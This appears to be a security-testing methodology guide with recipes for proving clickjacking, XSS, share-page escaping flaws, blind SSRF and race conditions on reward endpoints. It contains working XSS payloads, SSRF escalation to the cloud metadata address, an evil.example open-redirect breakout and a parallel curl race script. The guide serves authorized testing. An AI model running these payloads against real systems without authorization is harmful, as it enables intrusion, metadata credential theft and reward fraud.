# Render & Side-Effect Proofs

Concrete recipes for turning a render-level or side-effect suspicion into evidence. Every recipe ends in an assertion that either holds or does not; "the code looks unsafe" is not an output.

## Local headless Chromium (preferred over inference)

```bash
python3 -c "import playwright" || pip install playwright   # package
which chromium  # system browser; playwright can drive it via channel="chromium"
```

`scripts/dom_proof.py` wraps the two recipes below:

```bash
python3 scripts/dom_proof.py clickjack https://app.example/ --shot clickjack.png
python3 scripts/dom_proof.py xss "https://app.example/items/123" '<img src=x onerror=document.title=String.fromCharCode(88,83,83)>'
```

### Clickjacking

1. `curl -sD - -o /dev/null https://app.example/ | grep -icE 'x-frame-options|content-security-policy'` — zero means the app host sends neither.
2. Load an attacker page whose only content is `<iframe src="https://app.example/" width=1200 height=700>`, wait ~9 s, then enumerate `page.frames`.
3. Proof = (a) a child frame whose URL is the target, (b) the child frame's own `title` / `innerText` shows the real UI ("Log In", nav labels), (c) no console lines containing `frame-ancestors`, `X-Frame-Options` or `Refused to display`. Screenshot as supporting evidence.
4. Only framed-and-rendered counts. A blank frame or a browser error page is a failed PoC.

### Stored / reflected XSS

1. Post the payload through the real endpoint (`POST /api/comments/...`) with the session token. Keep the payload quote-light — `String.fromCharCode(...)` inside `onerror`/`onload` survives JSON, HTML and JS quoting.
2. Render the page the payload is supposed to appear on; scroll several times, lazy lists mount late.
3. Assert on **effects**, not on presence of text: `document.title` changed, `document.querySelectorAll('img[src="x"]').length > 0`, injected `<svg onload>` fired (set a title or a window flag).
4. Payload text found literally in `innerText` with no injected element = React/HTML escaping = not exploitable. Say so explicitly.

## Server-rendered share / OG pages

Share pages (`/s/{code}`, `/share/trade/{id}`) are the usual place where user strings reach raw HTML and inline JS. Check each of these and record the outcome:

```bash
# entity escaping inside <title>/meta
curl -s "$SHARE_URL" | grep -o 'PAYLOAD[^<]*'        # expect &quot; &lt; &gt;, not raw < > "
# inline JS composition
curl -s "$SHARE_URL" | grep -o 'window.location.replace([^<]*'
```

Failure modes worth confirming rather than assuming:

- **HTML context**: quotes/parentheses must come back as entities. HTML-escaped is *not* enough if the value is interpolated into an inline `<script>` string without JS escaping.
- **JS string context**: a `\"` payload that leaves a stray backslash sequence or an unencoded `"` breaks out. If the server instead URL-encodes (`%22`) and path-joins (`https://app.example/@evil.example`), both the XSS and the `userinfo@host` open-redirect breakouts fail — record that as tested-negative.
- **Scheme handling**: `javascript:` stripping plus a fixed host prefix is a control; report it as hardened, not as a bypass.

## Blind SSRF without a collaborator

```bash
# baseline resource and blackhole variant are otherwise identical
curl -s -o /tmp/base.bin -w 'base %{http_code} %{time_total} %{size_download}\n' "$RENDER_URL"
curl -s -o /tmp/hole.bin -w 'hole %{http_code} %{time_total} %{size_download}\n' "$RENDER_URL_2"
size -q /tmp/base.bin /tmp/hole.bin   # or: python3 -c "..." sha256 compare
```

Interpretation:

- byte-identical + latency delta < ~0.5 s → the URL fields are ignored → **not vulnerable**.
- output differs or latency jumps by the connect timeout → the server fetched; escalate by pointing the key at `http://169.254.169.254/latest/meta-data/` (IMDSv2 usually returns 401/403 — a *response* still proves the fetch) and at internal hostnames.
- Before blaming the target for "no callback", prove your sink is reachable from outside with an external fetcher or a known-open port. Non-standard ports are usually firewalled inbound, and that firewall has nothing to do with the target.

## Money-path side effects

```bash
# atomicity: N parallel claims, one should land
seq 12 | xargs -P12 -I{} curl -s -o /tmp/race_{}.json -w '%{http_code}\n' \
  -X POST -H "Authorization: Bearer $TOK" "$API/rewards/follow_x" | sort | uniq -c
python3 - <<'PY'
import json,glob
bodies=[json.load(open(f)) for f in glob.glob('/tmp/race_*.json')]
print('successes:', sum(1 for b in bodies if b.get('success')))
PY

# ledger isolation: same GET, different client-declared mode
for m in demo live; do curl -s -H "Authorization: Bearer $TOK" -H "X-App-Mode: $m" "$API/users/me/balance"; done | diff - || echo 'mode header ignored'

# server replay: fabricate the client value, read the server's verdict
# expect recomputed value + failReason (e.g. duplicate_input_log) => hardened
```

Rules: a second successful claim body means a real race — capture both bodies and the timestamps; identical balances across mode headers mean the demo ledger is separate and volume cannot be inflated from the client.
